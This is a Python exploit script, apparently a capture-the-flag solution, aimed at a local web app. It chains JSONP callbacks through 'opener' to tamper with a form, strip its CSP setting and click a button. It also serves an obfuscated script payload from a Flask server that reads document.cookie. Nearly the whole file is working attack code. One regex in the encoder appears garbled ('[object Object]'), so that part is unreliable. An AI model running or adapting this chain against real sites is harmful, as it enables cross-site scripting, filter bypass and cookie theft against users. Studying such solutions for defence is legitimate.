#!/usr/bin/env python3
import re
import requests
from flask import Flask, render_template

app = Flask(__name__)

HOST = "http://localhost:3000"

PAYLOAD = "console.log(document.cookie)"


def create_post(html):
    r = requests.post(HOST, json={
        "title": "test",
        "csp": "self",
        "date": "2026-01-01",
        "html": html,
    })
    assert r.ok, r.text
    return r.json()["url"].split("/")[-1]


def encode_payload(payload):
    def replace(match):
        props = match.group(0).split(".")
        props = [re.sub(r"[object Object]", lambda m: "\\"+oct(ord(m.group(0)))[2:], p) for p in props]
        return f"wind\\u006fw{''.join(f'[{chr(34)}{p}{chr(34)}]' for p in props)}"

    return re.sub(r"([\w.]+)", replace, payload)

@app.route('/')
def index():
    payload = f"<SCRIPT>{encode_payload(PAYLOAD)}</SCRIPT>"
    return render_template("index.html", host=HOST, some_id=some_id, payload=payload)

if __name__ == '__main__':
    dummy_id = create_post("dummy")
    print(dummy_id)

    form = "document.body.firstChild.nextElementSibling"
    button = f"{form}.firstElementChild.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling"
    some_id = create_post('\n'.join(f"<script src='/jsonp/{dummy_id}?callback=opener.{f}'></script>" for f in [
        f"{form}.title.setRangeText",
        f"{form}.csp.firstElementChild.remove",
        f"{form}.csp.firstElementChild.remove",
        f"{form}.date.stepUp",
        "HTML_UNSAFE_RE.compile",
        f"{button}.click",
    ]))
    print(HOST + f"/render/{some_id}")

    app.run(port=1337)
